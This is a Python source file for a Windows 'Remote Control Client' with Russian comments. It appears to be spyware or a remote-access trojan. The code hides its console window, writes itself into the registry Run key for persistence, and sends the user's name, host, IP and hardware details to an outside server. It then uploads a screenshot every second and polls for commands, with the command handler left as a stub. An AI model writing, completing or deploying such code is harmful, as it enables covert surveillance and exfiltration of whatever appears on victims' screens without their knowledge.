#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Remote Control Client
"""

import sys
import os
import ctypes
import time
import json
import base64
import socket
import uuid
import threading
import subprocess
import tempfile
import platform
import getpass
import hashlib
from datetime import datetime
from pathlib import Path

# === КОНСТАНТЫ ===
SERVER_URL = "https://shamancon.netlify.app"  # ЗАМЕНИ НА СВОЙ СЕРВЕР
CLIENT_VERSION = "1.0"
CLIENT_ID = None

# === УСТАНОВКА ЗАВИСИМОСТЕЙ ===
def install_deps():
    """Автоматическая установка зависимостей"""
    deps = [
        "requests==2.31.0",
        "mss==9.0.1",
        "Pillow==10.0.0",
        "psutil==5.9.6"
    ]
    
    print("[*] Installing dependencies...")
    for dep in deps:
        try:
            subprocess.check_call([sys.executable, "-m", "pip", "install", dep, "--quiet"])
            print(f"  ✓ {dep.split('==')[0]}")
        except:
            print(f"  ✗ {dep.split('==')[0]}")

# === ОСНОВНОЙ КОД ===
try:
    import requests
    import mss
    from PIL import Image
    from io import BytesIO
    import psutil
    import winreg
except ImportError:
    install_deps()
    import requests
    import mss
    from PIL import Image
    from io import BytesIO
    import psutil
    import winreg

# === ЛОГИРОВАНИЕ ===
def log(msg):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"[{timestamp}] {msg}")

# === ГЕНЕРАЦИЯ ID ===
def generate_id():
    """Генерация уникального ID клиента"""
    try:
        username = getpass.getuser()
        hostname = socket.gethostname()
        unique = f"{username}@{hostname}"
        return hashlib.sha256(unique.encode()).hexdigest()[:16]
    except:
        return str(uuid.uuid4())[:16]

# === КЛАСС КЛИЕНТА ===
class RemoteClient:
    def __init__(self):
        self.server_url = SERVER_URL
        self.client_id = generate_id()
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': f'RemoteClient/{CLIENT_VERSION}'
        })
        self.running = True
        self.registered = False
        
        log(f"Client ID: {self.client_id}")
        log(f"Server: {self.server_url}")
        log(f"User: {getpass.getuser()}")
        log(f"Host: {socket.gethostname()}")
    
    def hide_window(self):
        """Скрытие консольного окна"""
        try:
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass
    
    def add_to_startup(self):
        """Добавление в автозагрузку"""
        try:
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE
            )
            winreg.SetValueEx(
                key, "RemoteClient", 0,
                winreg.REG_SZ, sys.executable + ' "' + __file__ + '"'
            )
            winreg.CloseKey(key)
            log("Added to startup")
        except:
            log("Failed to add to startup")
    
    def register(self):
        """Регистрация на сервере"""
        try:
            data = {
                'target_id': self.client_id,
                'username': getpass.getuser(),
                'hostname': socket.gethostname(),
                'os': platform.platform(),
                'os_version': platform.version(),
                'architecture': platform.machine(),
                'processor': platform.processor(),
                'ip': socket.gethostbyname(socket.gethostname()),
                'all_ips': [socket.gethostbyname(socket.gethostname())],
                'ram_gb': psutil.virtual_memory().total // (1024**3),
                'cpu_cores': psutil.cpu_count(logical=True),
                'disk_gb': psutil.disk_usage('C:\\').total // (1024**3) if os.path.exists('C:\\') else 0,
                'version': CLIENT_VERSION
            }
            
            response = self.session.post(
                f"{self.server_url}/api/register",
                json=data,
                timeout=10
            )
            
            if response.status_code == 200:
                result = response.json()
                log(f"Registration successful: {self.client_id}")
                return True
            else:
                log(f"Registration failed: {response.status_code}")
                return False
                
        except Exception as e:
            log(f"Registration error: {e}")
            return False
    
    def capture_screen(self):
        """Захват экрана"""
        try:
            with mss.mss() as sct:
                monitor = sct.monitors[1]
                screenshot = sct.grab(monitor)
                
                img = Image.frombytes('RGB', (screenshot.width, screenshot.height), screenshot.rgb)
                
                # Уменьшаем размер для скорости
                if img.width > 1280:
                    ratio = 1280 / img.width
                    new_size = (1280, int(img.height * ratio))
                    img = img.resize(new_size, Image.Resampling.LANCZOS)
                
                buffer = BytesIO()
                img.save(buffer, 'JPEG', quality=70, optimize=True)
                buffer.seek(0)
                
                return {
                    'data': base64.b64encode(buffer.read()).decode('utf-8'),
                    'width': img.width,
                    'height': img.height
                }
        except Exception as e:
            log(f"Screen capture error: {e}")
            return None
    
    def send_screen(self, screen_data):
        """Отправка скриншота"""
        try:
            response = self.session.post(
                f"{self.server_url}/api/screen/{self.client_id}",
                json={
                    'screen': screen_data['data'],
                    'quality': 70,
                    'resolution': f"{screen_data['width']}x{screen_data['height']}",
                    'timestamp': int(time.time() * 1000)
                },
                timeout=5
            )
            return response.status_code == 200
        except:
            return False
    
    def send_heartbeat(self):
        """Отправка heartbeat"""
        try:
            response = self.session.post(
                f"{self.server_url}/api/heartbeat/{self.client_id}",
                json={
                    'timestamp': int(time.time() * 1000),
                    'performance': {
                        'cpu': psutil.cpu_percent(),
                        'memory': psutil.virtual_memory().percent,
                        'disk': psutil.disk_usage('C:\\').percent if os.path.exists('C:\\') else 0
                    }
                },
                timeout=5
            )
            return response.status_code == 200
        except:
            return False
    
    def check_commands(self):
        """Проверка команд"""
        try:
            response = self.session.get(
                f"{self.server_url}/api/commands?target_id={self.client_id}",
                timeout=5
            )
            
            if response.status_code == 200:
                commands = response.json()
                if commands:
                    log(f"Received {len(commands)} commands")
                    # Обработка команд здесь
                return True
        except Exception as e:
            log(f"Command check error: {e}")
        return False
    
    def run(self):
        """Основной цикл"""
        log("Starting client...")
        
        # Скрываем окно
        self.hide_window()
        
        # Добавляем в автозагрузку
        self.add_to_startup()
        
        # Регистрация
        if not self.register():
            log("Registration failed, waiting 30s...")
            time.sleep(30)
            if not self.register():
                log("Cannot register, exiting")
                return
        
        # Основной цикл
        last_heartbeat = 0
        last_screen = 0
        last_commands = 0
        
        while self.running:
            try:
                now = time.time()
                
                # Heartbeat каждые 15 секунд
                if now - last_heartbeat > 15:
                    if self.send_heartbeat():
                        log("Heartbeat sent")
                    last_heartbeat = now
                
                # Скриншот каждую секунду
                if now - last_screen > 1:
                    screen_data = self.capture_screen()
                    if screen_data:
                        if self.send_screen(screen_data):
                            log("Screen sent")
                    last_screen = now
                
                # Команды каждые 5 секунд
                if now - last_commands > 5:
                    self.check_commands()
                    last_commands = now
                
                time.sleep(0.5)
                
            except KeyboardInterrupt:
                self.running = False
                log("Stopped by user")
            except Exception as e:
                log(f"Main loop error: {e}")
                time.sleep(5)

# === ТОЧКА ВХОДА ===
if __name__ == "__main__":
    client = RemoteClient()
    client.run()